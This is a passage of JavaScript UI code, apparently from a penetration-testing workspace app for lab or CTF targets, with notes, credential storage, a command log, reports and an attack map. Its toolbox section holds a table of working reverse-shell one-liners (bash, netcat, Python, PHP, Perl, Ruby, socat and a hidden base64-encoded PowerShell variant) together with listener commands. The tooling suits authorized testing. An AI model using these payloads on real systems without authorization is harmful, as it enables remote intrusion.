  const tags = [...txt.matchAll(/([A-Za-z][\w\-]*)\[([^\]]*)\]/g)]
  if (!tags.length) return null
  return '<ul class="finding-list">' + tags.map(([, k, v]) => `<li><b>${esc(k)}</b>  ${esc(v || '(detected)')}</li>`).join('') + '</ul>'
}

// ---------- NOTES / LOOT TABS ----------
let activeTab = 'output'
const tabButtons = { output: $('tab-output'), notes: $('tab-notes'), loot: $('tab-loot'), creds: $('tab-creds'), checklist: $('tab-checklist'), log: $('tab-log') }
const notesView = $('notes-view')
const lootView = $('loot-view')
const savedMsg = $('note-saved-msg')
let noteTimer = null
let noteDirty = false

async function loadNote(type) {
  const el = type === 'notes' ? notesView : lootView
  el.value = await api.invoke('read-note', type)
  el.disabled = false
  // no box picked = scratch notes (lessons, practice) — still saved
  const where = target.workspace ? 'this box' : 'scratch — no box picked'
  el.placeholder = type === 'notes'
    ? `Notes for ${where}…  (autosaves · Ctrl+S)`
    : `Creds, hashes, flags (${where})…  (autosaves · Ctrl+S)`
}
// saves whatever's pending NOW — called before anything that changes which
// box the main process writes to, so text never lands in the wrong box
async function flushNote() {
  clearTimeout(noteTimer)
  if (!noteDirty || (activeTab !== 'notes' && activeTab !== 'loot')) { noteDirty = false; return }
  noteDirty = false
  const text = (activeTab === 'notes' ? notesView : lootView).value
  await api.invoke('write-note', activeTab, text)
  savedMsg.classList.remove('hidden')
  setTimeout(() => savedMsg.classList.add('hidden'), 1200)
}
for (const el of [notesView, lootView]) {
  el.addEventListener('keydown', (e) => {
    if (e.ctrlKey && e.key.toLowerCase() === 's') { e.preventDefault(); noteDirty = true; flushNote() }
  })
  el.addEventListener('input', () => {
    noteDirty = true
    clearTimeout(noteTimer)
    noteTimer = setTimeout(flushNote, 700)
  })
}
async function switchTab(tab) {
  await flushNote()
  activeTab = tab
  for (const [k, btn] of Object.entries(tabButtons)) btn.classList.toggle('active', k === tab)
  $('output-pane').classList.toggle('hidden', tab !== 'output')
  notesView.classList.toggle('hidden', tab !== 'notes')
  lootView.classList.toggle('hidden', tab !== 'loot')
  $('creds-pane').classList.toggle('hidden', tab !== 'creds')
  $('checklist-pane').classList.toggle('hidden', tab !== 'checklist')
  $('log-pane').classList.toggle('hidden', tab !== 'log')
  $('btn-refresh-output').classList.toggle('hidden', tab !== 'output')
  if (tab === 'notes' || tab === 'loot') { await loadNote(tab); (tab === 'notes' ? notesView : lootView).focus() }
  if (tab === 'creds') { renderCreds(); $('cred-user').focus() }
  if (tab === 'checklist') { renderChecklist(); $('check-input').focus() }
  if (tab === 'log') renderLog()
}
for (const tab of Object.keys(tabButtons)) tabButtons[tab].onclick = () => switchTab(tab)
window.addEventListener('beforeunload', () => { if (noteDirty) flushNote() })

// ---------- BOX DATA (ports + creds) ----------
async function loadBox() {
  box = await api.invoke('read-box')   // no box = scratch data
  renderPorts(); renderCreds(); renderChecklist(); updateTargetDisplay(); updateLogBadge()
  if (activeTab === 'log') renderLog()
  await autoPorts(true)
}
function saveBox() {
  api.invoke('write-box', box)
}

// ---------- PORTS (auto from nmap, or typed by hand) ----------
const inPorts = $('in-ports')
function renderPorts() {
  const on = !!target.workspace
  inPorts.disabled = !on
  $('btn-ports-auto').disabled = !on
  inPorts.value = box.ports
  inPorts.placeholder = on ? 'auto from nmap' : 'pick a box'
  inPorts.classList.toggle('manual', box.portsManual)
  $('btn-ports-auto').classList.toggle('on', on && !box.portsManual)
  inPorts.title = box.portsManual
    ? 'Typed by you — click AUTO to fill from nmap again'
    : 'Filled automatically from this box\'s nmap scans (type to override)'
}
// quiet = don't toast (used when just switching boxes)
async function autoPorts(quiet = false) {
  if (!target.workspace || box.portsManual) return
  const found = await api.invoke('get-ports')
  if (found === box.ports) return
  box.ports = found
  saveBox(); renderPorts(); renderExamples()
  if (!quiet && found) toast(`Ports from nmap: ${found}`)
}
function commitPorts() {
  if (!target.workspace) return
  // keep only real ports / ranges ("22", "1-1000") — this ends up in the shell
  const typed = (inPorts.value.match(/\d+(?:-\d+)?/g) || []).join(',')
  if (typed === box.ports && box.portsManual) return renderPorts()
  if (!typed) {
    // cleared the box → go back to automatic
    box.portsManual = false
    box.ports = ''
    saveBox(); renderPorts(); renderExamples(); autoPorts()
    return
  }
  if (typed === box.ports) return renderPorts()   // unchanged, stay automatic
  box.ports = typed
  box.portsManual = true
  saveBox(); renderPorts(); renderExamples()
  toast('Ports set by hand')
}
inPorts.addEventListener('keydown', (e) => {
  if (e.key === 'Enter') { commitPorts(); term.focus() }
  else if (e.key === 'Escape') { renderPorts(); term.focus() }
})
inPorts.addEventListener('blur', commitPorts)
$('btn-ports-auto').onclick = async () => {
  box.portsManual = false
  box.ports = ''
  renderPorts()
  await autoPorts(true)
  saveBox(); renderPorts(); renderExamples()
  toast(box.ports ? `Ports from nmap: ${box.ports}` : 'No open ports in nmap output yet')
}

// ---------- CREDS ----------
const credInputs = ['cred-user', 'cred-pass', 'cred-hash', 'cred-note'].map($)
function renderCreds() {
  const list = $('cred-list')
  const count = $('cred-count')
  count.textContent = box.creds.length
  count.classList.toggle('hidden', !box.creds.length)
  list.innerHTML = ''
  if (!box.creds.length) {
    list.innerHTML = '<div class="empty">No creds yet.<br>Add a user + password or hash above.</div>'
    return
  }
  box.creds.forEach((c, i) => {
    const el = document.createElement('div')
    el.className = 'cred' + (i === box.activeCred ? ' active' : '')
    el.title = i === box.activeCred ? 'In use — click to stop using it' : 'Click to use in the playbook'
    el.innerHTML = `
      <div class="cred-top">
        <span class="cred-dot"></span>
        <span class="cred-user">${esc(c.user || '(no user)')}</span>
        ${i === box.activeCred ? '<span class="cred-tag">IN USE</span>' : ''}
      </div>
      ${c.pass ? '<div class="cred-line"><span class="k">pass</span><span class="v">••••••</span></div>' : ''}
      ${c.hash ? `<div class="cred-line"><span class="k">hash</span><span class="v">${esc(c.hash.length > 18 ? c.hash.slice(0, 18) + '…' : c.hash)}</span></div>` : ''}
      ${c.note ? `<div class="cred-note">${esc(c.note)}</div>` : ''}`
    const actions = document.createElement('div')
    actions.className = 'cred-actions'
    const addBtn = (label, title, fn) => {
      const b = document.createElement('button')
      b.className = 'mini ghost'
      b.textContent = label
      b.title = title
      b.onclick = (e) => { e.stopPropagation(); fn() }
      actions.appendChild(b)
    }
    const copy = async (what, val) => {
      const ok = await api.invoke('copy-text', val)
      toast(ok ? `Copied ${what}` : 'Copy failed')
    }
    if (c.pass) addBtn('copy pass', 'Copy password', () => copy('password', c.pass))
    if (c.hash) addBtn('copy hash', 'Copy hash', () => copy('hash', c.hash))
    addBtn('×', 'Delete this cred', () => {
      if (!confirm(`Delete cred "${c.user || '(no user)'}"?`)) return
      box.creds.splice(i, 1)
      if (box.activeCred === i) box.activeCred = -1
      else if (box.activeCred > i) box.activeCred--
      credsChanged()
    })
    el.appendChild(actions)
    el.onclick = () => {
      box.activeCred = box.activeCred === i ? -1 : i
      credsChanged()
      toast(box.activeCred === i ? `Using ${c.user || 'cred'} in the playbook` : 'Cred not in use')
    }
    list.appendChild(el)
  })
}
function credsChanged() {
  saveBox(); renderCreds(); renderExamples(); updateTargetDisplay()
}
function addCred() {
  const [user, pass, hash, note] = credInputs.map(i => i.value.trim())
  if (!user && !pass && !hash) { $('cred-user').focus(); return }
  box.creds.push({ user, pass, hash, note })
  // the first cred of a box goes straight into use — that's nearly always wanted
  if (box.activeCred < 0) box.activeCred = box.creds.length - 1
  credInputs.forEach(i => { i.value = '' })
  credsChanged()
  $('cred-user').focus()
  toast('Cred saved')
}
$('cred-add').onclick = addCred
credInputs.forEach(i => i.addEventListener('keydown', (e) => { if (e.key === 'Enter') addCred() }))

// ---------- CHECKLIST ----------
const checkInput = $('check-input')
function renderChecklist() {
  const list = $('check-list')
  const items = box.checklist || []
  const done = items.filter(c => c.done).length
  const pct = items.length ? Math.round(done / items.length * 100) : 0
  $('check-bar').style.width = pct + '%'
  $('check-bar').classList.toggle('full', pct === 100 && items.length > 0)
  $('check-label').textContent = items.length ? `${done}/${items.length}` : ''
  const badge = $('check-count')
  badge.textContent = items.length ? `${done}/${items.length}` : ''
  badge.classList.toggle('hidden', !items.length)
  badge.classList.toggle('all-done', items.length > 0 && done === items.length)
  list.innerHTML = ''
  if (!items.length) { list.innerHTML = '<div class="empty">No steps. Add one above, or reset to the default list.</div>'; return }
  items.forEach((c, i) => {
    const el = document.createElement('div')
    el.className = 'check' + (c.done ? ' done' : '')
    const boxEl = document.createElement('span')
    boxEl.className = 'check-box'
    boxEl.textContent = c.done ? '✓' : ''
    const txt = document.createElement('span')
    txt.className = 'check-text'
    txt.textContent = c.text
    const del = document.createElement('span')
    del.className = 'check-del'; del.textContent = '×'; del.title = 'Remove this step'
    del.onclick = (e) => { e.stopPropagation(); box.checklist.splice(i, 1); checklistChanged() }
    el.append(boxEl, txt, del)
    el.onclick = () => { c.done = !c.done; checklistChanged() }
    list.appendChild(el)
  })
}
function checklistChanged() { saveBox(); renderChecklist() }
function addCheck() {
  const text = checkInput.value.trim()
  if (!text) return
  box.checklist.push({ text, done: false })
  checkInput.value = ''
  checklistChanged()
}
$('check-add').onclick = addCheck
checkInput.addEventListener('keydown', (e) => { if (e.key === 'Enter') addCheck() })
$('check-reset').onclick = async () => {
  if (!confirm('Reset this box to the default checklist? Your current steps are replaced.')) return
  box.checklist = undefined          // undefined -> main process re-seeds the template
  await api.invoke('write-box', box)
  box = await api.invoke('read-box')
  renderChecklist()
  toast('Checklist reset')
}

// ---------- COMMAND LOG ----------
// Sends a command to the terminal AND records it in this box's log.
async function insertToTerm(cmd) {
  sendInsert(cmd)
  await api.invoke('append-log', cmd)
  updateLogBadge()
  if (activeTab === 'log') renderLog()
}
async function updateLogBadge() {
  const badge = $('log-count')
  const log = await api.invoke('read-log')
  badge.textContent = log.length || ''
  badge.classList.toggle('hidden', !log.length)
}
async function renderLog() {
  const list = $('log-list')
  const log = await api.invoke('read-log')
  if (!log.length) { list.innerHTML = '<div class="empty">Nothing yet. Commands you click in the playbook or send from the toolbox show up here.</div>'; return }
  list.innerHTML = ''
  // newest first
  log.slice().reverse().forEach((e, ri) => {
    const i = log.length - 1 - ri
    const el = document.createElement('div')
    el.className = 'log-row'
    el.title = 'Click to send this command again'
    el.innerHTML = `<span class="log-time">${esc(logTime(e.t))}</span><span class="log-cmd">${esc(e.cmd)}</span>`
    const del = document.createElement('span')
    del.className = 'log-del'; del.textContent = '×'; del.title = 'Remove from log'
    del.onclick = async (ev) => { ev.stopPropagation(); await api.invoke('delete-log-entry', i); updateLogBadge(); renderLog() }
    el.appendChild(del)
    el.onclick = () => { sendInsert(e.cmd); term.focus(); toast('Sent again') }
    list.appendChild(el)
  })
}
function logTime(ms) {
  const d = new Date(ms)
  return d.toLocaleString([], { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' })
}
$('log-clear').onclick = async () => {
  if (!confirm('Clear the command log for this box?')) return
  await api.invoke('clear-log')
  updateLogBadge(); renderLog(); toast('Log cleared')
}

// ---------- REPORT ----------
const reportModal = $('modal-report')
let reportMd = ''
async function openReport() {
  if (!target.workspace) { toast('Pick a box first'); return }
  reportMd = await api.invoke('build-report')
  $('report-text').textContent = reportMd || '(nothing to report yet)'
  $('report-sub').textContent = target.workspace
  $('report-result').classList.add('hidden')
  reportModal.classList.remove('hidden')
}
async function saveReport(format) {
  const r = await api.invoke('export-report', format)
  const box = $('report-result')
  box.classList.remove('hidden')
  if (r.ok) { box.className = 'report-result ok'; box.textContent = 'Saved → ' + r.path }
  else { box.className = 'report-result bad'; box.textContent = 'Could not save: ' + (r.error || 'unknown') }
}
$('btn-report').onclick = openReport
$('report-close').onclick = () => reportModal.classList.add('hidden')
$('report-md').onclick = () => saveReport('md')
$('report-pdf').onclick = () => saveReport('pdf')
$('report-html').onclick = () => saveReport('html')
$('report-copy').onclick = async () => { const ok = await api.invoke('copy-text', reportMd); toast(ok ? 'Markdown copied' : 'Copy failed') }

// ---------- ATTACK MAP (full-window) ----------
// A branching picture of the whole box: target -> open ports -> the steps you
// ran against each -> what each step found, with the box's goals off to the
// side. It's all derived in the main process from this box's nmap scans, its
// command log and the files those commands wrote, so it fills in by itself.
// Click a node to inspect it and act: aim the playbook at a port, re-run a step,
// or dig deeper into a finding.
let mapOpen = false
let focusTools = null        // Set of playbook tool-groups to show, or null for all
let currentFocusKey = null   // which service the playbook is aimed at
let selectedNodeId = null

// service name (from nmap) -> which playbook groups matter, and a short label
const SERVICE_FOCUS = [
  { key: 'web',      match: /http|ssl\/http|http-proxy|http-alt/i, label: 'web',       tools: ['curl', 'gobuster', 'ffuf', 'feroxbuster', 'nikto', 'whatweb', 'wpscan', 'sqlmap', 'git'] },
  { key: 'smb',      match: /microsoft-ds|netbios|samba|\bsmb\b/i,  label: 'SMB',       tools: ['smb', 'netexec', 'rpc', 'impacket'] },
  { key: 'winrm',    match: /winrm|wsman/i,                         label: 'WinRM',     tools: ['evil-winrm', 'netexec'] },
  { key: 'ldap',     match: /ldap/i,                                label: 'LDAP / AD', tools: ['ldap', 'bloodhound', 'impacket', 'kerbrute'] },
  { key: 'kerberos', match: /kerberos/i,                            label: 'Kerberos',  tools: ['impacket', 'kerbrute'] },
  { key: 'ssh',      match: /ssh/i,                                 label: 'SSH',       tools: ['ssh', 'hydra'] },
  { key: 'ftp',      match: /ftp/i,                                 label: 'FTP',       tools: ['ftp'] },
  { key: 'snmp',     match: /snmp/i,                                label: 'SNMP',      tools: ['snmp'] },
  { key: 'dns',      match: /domain|\bdns\b/i,                      label: 'DNS',       tools: ['dns'] },
  { key: 'nfs',      match: /nfs|rpcbind|mountd/i,                  label: 'NFS',       tools: ['nfs'] }
]
function focusFor(service) { return SERVICE_FOCUS.find(f => f.match.test(service || '')) || null }

function showFocusBar(text) { $('focus-text').textContent = text; $('focus-bar').classList.remove('hidden') }
function hideFocusBar() { $('focus-bar').classList.add('hidden') }
$('focus-clear').onclick = () => clearFocus()
function setFocus(service, label, port) {
  const f = focusFor(service)
  if (!f) return false
  focusTools = new Set(f.tools); currentFocusKey = f.key
  showFocusBar(`${port || ''} ${f.label}`.trim())
  renderExamples()
  return true
}
function clearFocus() {
  if (!focusTools) return
  focusTools = null; currentFocusKey = null
  hideFocusBar(); renderExamples()
  if (mapOpen) renderMap()
}

// open / close the full-window map
function openMap() {
  if (!target.workspace) { toast('Pick or create a box first'); return }
  mapOpen = true
  $('map-screen').classList.remove('hidden')
  $('map-target').textContent = [target.target, target.domain].filter(Boolean).join(' · ') || '(no target set)'
  renderMap()
}
function closeMap() { mapOpen = false; $('map-screen').classList.add('hidden') }
$('btn-map').onclick = () => mapOpen ? closeMap() : openMap()
$('map-close').onclick = closeMap
$('map-refresh').onclick = () => renderMap()

// turn a logged command into { tool, rest } for a compact label
function splitCmd(cmd) {
  const toks = cmd.trim().split(/\s+/)
  let i = 0
  while (i < toks.length && (toks[i] === 'sudo' || /^[A-Za-z_][A-Za-z0-9_]*=/.test(toks[i]))) i++
  const tool = (toks[i] || cmd).split('/').pop()
  return { tool, rest: toks.slice(i + 1).join(' ') }
}
function mapNodeHtml(n, left, top, w) {
  let title = '', sub = '', full = n.label || ''
  if (n.kind === 'root') { title = n.label; sub = n.domain || 'target'; full = [n.label, n.domain].filter(Boolean).join(' · ') }
  else if (n.kind === 'host') { title = 'host'; sub = 'host-wide / unplaced' }
  else if (n.kind === 'port') { title = n.label; sub = [n.service, n.version].filter(Boolean).join(' · ') || 'open'; full = sub }
  else if (n.kind === 'goal') { title = 'objective'; sub = 'end goals' }
  else if (n.kind === 'goalitem') { title = (n.done ? '✓ ' : '') + n.label; full = n.label }
  else if (n.kind === 'find') { title = n.label; sub = n.detail || ''; full = n.label + (n.detail ? '  (' + n.detail + ')' : '') }
  else { const sc = splitCmd(n.cmd); title = sc.tool; sub = sc.rest; full = n.cmd }
  const cls = ['map-node', 'map-' + n.kind]
  if (n.kind === 'port' && currentFocusKey && focusFor(n.service) && focusFor(n.service).key === currentFocusKey) cls.push('focused')
  if (n.hot) cls.push('hot')
  if (n.kind === 'goalitem' && n.done) cls.push('done')
  if (n.id === selectedNodeId) cls.push('selected')
  const count = n.count > 1 ? `<span class="map-count">×${n.count}</span>` : ''
  return `<div class="${cls.join(' ')}" data-nid="${esc(n.id)}" style="left:${left}px;top:${top}px;width:${w}px" title="${esc(full)}">` +
    `<div class="map-title">${esc(title)}${count}</div>` + (sub ? `<div class="map-sub">${esc(sub)}</div>` : '') + '</div>'
}

async function renderMap() {
  if (!mapOpen) return
  const scroll = $('map-scroll')
  const keepL = scroll.scrollLeft, keepT = scroll.scrollTop
  if (!target.workspace) { scroll.innerHTML = '<div class="empty">Pick or create a box first.</div>'; return }
  const tree = await api.invoke('build-tree')
  if (!tree || !tree.children.length) {
    scroll.innerHTML = '<div class="empty big">Nothing to map yet.<br>Set a target and run an nmap scan from the playbook — open ports, the steps you take, and what they find all branch out here.</div>'
    return
  }
  const COL = 236, ROW = 54, PADX = 24, PADY = 24, NODEW = 190, NODEH = 44
  let rowCounter = 0, maxDepth = 0
  const place = (node, depth) => {
    node.depth = depth; maxDepth = Math.max(maxDepth, depth)
    if (node.children && node.children.length) {
      node.children.forEach(c => place(c, depth + 1))
      node.row = (node.children[0].row + node.children[node.children.length - 1].row) / 2
    } else node.row = rowCounter++
  }
  place(tree, 0)
  const rows = Math.max(rowCounter, 1)
  const width = PADX * 2 + maxDepth * COL + NODEW
  const height = PADY * 2 + rows * ROW
  const xOf = n => PADX + n.depth * COL
  const yOf = n => PADY + n.row * ROW + ROW / 2

  const nodes = [], edges = [], byId = {}
  const walk = (n, parent) => { nodes.push(n); byId[n.id] = n; if (parent) edges.push([parent, n]); (n.children || []).forEach(c => walk(c, n)) }
  walk(tree, null)

  let svg = `<svg class="map-wires" width="${width}" height="${height}">`
  for (const [a, b] of edges) {
    const x1 = xOf(a) + NODEW, y1 = yOf(a), x2 = xOf(b), y2 = yOf(b), mx = (x1 + x2) / 2
    svg += `<path class="wire wire-${b.kind}${b.hot ? ' hot' : ''}" d="M${x1},${y1} C${mx},${y1} ${mx},${y2} ${x2},${y2}"/>`
  }
  svg += '</svg>'
  let html = `<div class="map-canvas" style="width:${width}px;height:${height}px">${svg}`
  for (const n of nodes) html += mapNodeHtml(n, xOf(n), yOf(n) - NODEH / 2, NODEW)
  html += '</div>'
  scroll.innerHTML = html
  scroll.scrollLeft = keepL; scroll.scrollTop = keepT

  for (const n of nodes) {
    const el = scroll.querySelector(`[data-nid="${CSS.escape(n.id)}"]`)
    if (el) el.onclick = () => selectNode(n)
  }
  // keep the inspector live during auto-refresh
  if (selectedNodeId && byId[selectedNodeId]) renderInspector(byId[selectedNodeId])
}

function selectNode(n) {
  selectedNodeId = n.id
  for (const el of $('map-scroll').querySelectorAll('.map-node')) el.classList.toggle('selected', el.dataset.nid === n.id)
  if (n.kind === 'port') { const f = focusFor(n.service); if (f) setFocus(n.service, f.label, n.label) }
  if (n.kind === 'root' || n.kind === 'host') clearFocus()
  renderInspector(n)
}

// ---- inspector: details + what to do next ----
function insRow(label, value) { return `<div class="ins-row"><span class="ins-k">${esc(label)}</span><span class="ins-v">${esc(value)}</span></div>` }
function insCmd(cmd, note) {
  const el = document.createElement('div')
  el.className = 'ins-cmd'
  el.innerHTML = `<div class="ins-cmd-line">${prettyCmd(fillVars(cmd, true))}</div>` + (note ? `<div class="ins-cmd-note">${esc(note)}</div>` : '')
  el.title = 'Send to the terminal'
  el.onclick = async () => { await insertToTerm(fillVars(cmd)); el.classList.add('sent'); setTimeout(() => el.classList.remove('sent'), 700); toast('Sent — close the map to run it'); renderMap() }
  return el
}
function renderInspector(n) {
  const box = $('map-inspector')
  box.innerHTML = ''
  const head = (t, s) => { const h = document.createElement('div'); h.className = 'ins-head'; h.innerHTML = `<div class="ins-title">${esc(t)}</div>` + (s ? `<div class="ins-sub">${esc(s)}</div>` : ''); box.appendChild(h) }
  const add = (html) => { const d = document.createElement('div'); d.innerHTML = html; box.appendChild(d) }

  if (n.kind === 'root') {
    head(n.label, n.domain || 'target')
    const ports = (n.children || []).filter(c => c.kind === 'port')
    add(insRow('open ports', String(ports.length)) + (ports.length ? insRow('ports', ports.map(p => p.label.split('/')[0]).join(', ')) : ''))
    add('<div class="ins-tip">Click a port to aim the playbook at it. Each step you run branches off it, and what it finds branches off the step.</div>')
    return
  }
  if (n.kind === 'host') { head('host', 'host-wide / unplaced steps'); add('<div class="ins-tip">Whole-host scans (like plain nmap) and anything not tied to one port live here.</div>'); return }
  if (n.kind === 'goal') { head('objective', 'end goals'); const done = (n.children || []).filter(c => c.done).length; add(insRow('progress', `${done}/${(n.children || []).length} done`)); add('<div class="ins-tip">These come from this box’s checklist — tick them off in the CHECK tab.</div>'); return }
  if (n.kind === 'goalitem') { head(n.label, n.done ? 'done ✓' : 'not yet'); add('<div class="ins-tip">Update goals from the CHECK tab.</div>'); return }

  if (n.kind === 'port') {
    const f = focusFor(n.service)
    head(n.label, [n.service, n.version].filter(Boolean).join(' · ') || 'open')
    if (f) {
      const cmds = allExamples.filter(x => f.tools.includes(x.tool))
      add(`<div class="ins-label">Next steps against ${esc(f.label)} <span class="dim">(${cmds.length})</span></div>`)
      if (!cmds.length) add('<div class="ins-tip">No playbook commands for this service.</div>')
      for (const ex of cmds.slice(0, 30)) box.appendChild(insCmd(ex.command, ex.name))
    } else {
      add(`<div class="ins-tip">No playbook steps mapped for <b>${esc(n.service || 'this service')}</b>. Use the playbook or terminal directly.</div>`)
    }
    return
  }
  if (n.kind === 'cmd') {
    const sc = splitCmd(n.cmd)
    head(sc.tool, n.count > 1 ? `run ${n.count}×` : 'one run')
    add(`<div class="ins-cmdfull">${prettyCmd(fillVars(n.cmd, true))}</div>`)
    const finds = (n.children || []).filter(c => !c.more)
    add(insRow('found', finds.length ? String(finds.length) + (n.children.some(c => c.more) ? '+' : '') : 'nothing parsed'))
    const run = document.createElement('button'); run.className = 'mini'; run.textContent = 'Run again'
    run.onclick = () => { sendInsert(n.cmd); toast('Sent again'); }
    box.appendChild(run)
    const copy = document.createElement('button'); copy.className = 'mini ghost'; copy.textContent = 'Copy'
    copy.onclick = async () => { const ok = await api.invoke('copy-text', n.cmd); toast(ok ? 'Copied' : 'Copy failed') }
    box.appendChild(copy)
    return
  }
  if (n.kind === 'find') {
    head(n.label, n.detail || '')
    const isPath = n.label.startsWith('/')
    const cp = document.createElement('button'); cp.className = 'mini ghost'; cp.textContent = 'Copy'
    cp.onclick = async () => { const ok = await api.invoke('copy-text', n.label); toast(ok ? 'Copied' : 'Copy failed') }
    box.appendChild(cp)
    if (isPath && target.target) {
      const base = `http://${target.target}${n.label.replace(/\/+$/, '')}`
      add('<div class="ins-label">Dig deeper</div>')
      box.appendChild(insCmd(`curl -i ${base}`, 'fetch it'))
      box.appendChild(insCmd(`ffuf -u ${base}/FUZZ -w {WORDLIST} -ac -o {OUT}/ffuf/deep.json -of json`, 'content-bust under here'))
    } else {
      add('<div class="ins-tip">A detail pulled from this step’s output.</div>')
    }
    return
  }
}

// ---------- FX (glow / scanlines / motion) ----------
function applyFx(on) {
  document.body.classList.toggle('fx-off', !on)
  $('btn-fx').classList.toggle('on', on)
  $('btn-fx').textContent = on ? 'FX' : 'FX off'
}
applyFx(prefs.get('fx', true))
$('btn-fx').onclick = () => {
  const on = document.body.classList.contains('fx-off')
  prefs.set('fx', on)
  applyFx(on)
  toast(on ? 'Effects on' : 'Effects off')
}

// ---------- TOOLBOX: reverse shells + hash ID ----------
const tbModal = $('modal-toolbox')
// %H / %P get replaced with host / port. Payloads are the common revshells set.
const SHELLS = {
  'bash-i':        `bash -c 'bash -i >& /dev/tcp/%H/%P 0>&1'`,
  'bash-196':      `0<&196;exec 196<>/dev/tcp/%H/%P; sh <&196 >&196 2>&196`,
  'sh':            `sh -i >& /dev/tcp/%H/%P 0>&1`,
  'nc-mkfifo':     `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc %H %P >/tmp/f`,
  'nc-e':          `nc -e /bin/sh %H %P`,
  'python3':       `python3 -c 'import socket,subprocess,os,pty;s=socket.socket();s.connect(("%H",%P));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`,
  'php':           `php -r '$sock=fsockopen("%H",%P);exec("/bin/sh -i <&3 >&3 2>&3");'`,
  'perl':          `perl -e 'use Socket;$i="%H";$p=%P;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
  'ruby':          `ruby -rsocket -e'f=TCPSocket.open("%H",%P).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
  'socat':         `socat TCP:%H:%P EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
  'powershell':    `powershell -nop -W hidden -noni -c "$c=New-Object System.Net.Sockets.TCPClient('%H',%P);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sby=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sby,0,$sby.Length);$s.Flush()};$c.Close()"`
}
// PowerShell's -EncodedCommand wants the inner script as base64 of UTF-16LE
function psEncode(host, port) {
  const inner = SHELLS.powershell.replace(/^powershell -nop -W hidden -noni -c "/, '').replace(/"$/, '')
    .replace(/%H/g, host).replace(/%P/g, port)
  let bin = ''
  for (const ch of inner) { const c = ch.charCodeAt(0); bin += String.fromCharCode(c & 0xff, (c >> 8) & 0xff) }
  return 'powershell -nop -W hidden -e ' + btoa(bin)
}
function genShell() {
  const host = $('tb-lhost').value.trim() || '<lhost>'
  const port = ($('tb-lport').value.trim().match(/\d+/) || ['4444'])[0]
  const type = $('tb-shell-type').value
  const cmd = type === 'powershell-b64'
    ? psEncode(host, port)
    : SHELLS[type].replace(/%H/g, host).replace(/%P/g, port)
  $('tb-shell-out').textContent = cmd
  const listener = type === 'socat'
    ? `socat -d -d TCP-LISTEN:${port},reuseaddr FILE:\`tty\`,raw,echo=0`
    : `nc -lvnp ${port}`
  $('tb-listen-out').textContent = listener
  return { cmd, listener }
}
function openToolbox() {
  if (vpnIp && !$('tb-lhost').value.trim()) $('tb-lhost').value = vpnIp
  genShell()
  tbModal.classList.remove('hidden')
}
$('btn-toolbox').onclick = openToolbox
$('tb-close').onclick = () => tbModal.classList.add('hidden')
;['tb-lhost', 'tb-lport'].forEach(id => $(id).addEventListener('input', genShell))
$('tb-shell-type').addEventListener('change', genShell)
function tbSubTab(which) {
  $('tb-tab-shell').classList.toggle('active', which === 'shell')
  $('tb-tab-hash').classList.toggle('active', which === 'hash')
  $('tb-shell').classList.toggle('hidden', which !== 'shell')
  $('tb-hash').classList.toggle('hidden', which !== 'hash')
  if (which === 'hash') $('tb-hash-in').focus()
}
$('tb-tab-shell').onclick = () => tbSubTab('shell')
$('tb-tab-hash').onclick = () => tbSubTab('hash')
const sendToTerm = (text) => { insertToTerm(text); tbModal.classList.add('hidden'); term.focus(); toast('Sent to terminal') }
const copyText = async (text) => { const ok = await api.invoke('copy-text', text); toast(ok ? 'Copied' : 'Copy failed') }
$('tb-shell-copy').onclick = () => copyText(genShell().cmd)
$('tb-shell-insert').onclick = () => sendToTerm(genShell().cmd)
$('tb-listen-copy').onclick = () => copyText(genShell().listener)
$('tb-listen-insert').onclick = () => sendToTerm(genShell().listener)

// ---- hash identifier: regex rules, most specific first ----
const HASH_RULES = [
  { re: /^\$2[aby]\$\d\d\$[./A-Za-z0-9]{53}$/, name: 'bcrypt', m: 3200, john: 'bcrypt' },
  { re: /^\$6\$/, name: 'sha512crypt (Unix)', m: 1800, john: 'sha512crypt' },
  { re: /^\$5\$/, name: 'sha256crypt (Unix)', m: 7400, john: 'sha256crypt' },
  { re: /^\$1\$/, name: 'md5crypt (Unix)', m: 500, john: 'md5crypt' },
  { re: /^\$apr1\$/, name: 'Apache apr1 (md5)', m: 1600, john: 'md5crypt' },
  { re: /^\$y\$/, name: 'yescrypt', m: null, john: 'crypt' },
  { re: /^\$krb5tgs\$23\$/, name: 'Kerberos 5 TGS-REP (RC4)', m: 13100, john: 'krb5tgs' },
  { re: /^\$krb5asrep\$23\$/, name: 'Kerberos 5 AS-REP (RC4)', m: 18200, john: 'krb5asrep' },
  { re: /^\$krb5tgs\$17\$/, name: 'Kerberos 5 TGS-REP (AES128)', m: 19600, john: 'krb5tgs' },
  { re: /^\$krb5tgs\$18\$/, name: 'Kerberos 5 TGS-REP (AES256)', m: 19700, john: 'krb5tgs' },
  { re: /^{SSHA}/, name: 'LDAP SSHA', m: 111, john: 'ssha' },
  { re: /^\*[A-F0-9]{40}$/i, name: 'MySQL 4.1+ (SHA1)', m: 300, john: 'mysql-sha1' },
  { re: /^[^\\/:*?"<>|]+::[^:]*:[a-f0-9]{16}:[a-f0-9]{32}:[a-f0-9]+$/i, name: 'NetNTLMv2', m: 5600, john: 'netntlmv2' },
  { re: /^[a-f0-9]{32}:[a-f0-9]{32}$/i, name: 'NTLMv1 / double-MD5', m: 5500, john: 'netntlm' },
  { re: /^[a-f0-9]{32}:.+$/i, name: 'md5($pass.$salt) or NTLM:salt', m: 10, john: 'dynamic' },
  { re: /^[a-f0-9]{128}$/i, name: 'SHA-512', m: 1700, john: 'raw-sha512' },
  { re: /^[a-f0-9]{96}$/i, name: 'SHA-384', m: 10800, john: 'raw-sha384' },
  { re: /^[a-f0-9]{64}$/i, name: 'SHA-256', m: 1400, john: 'raw-sha256' },
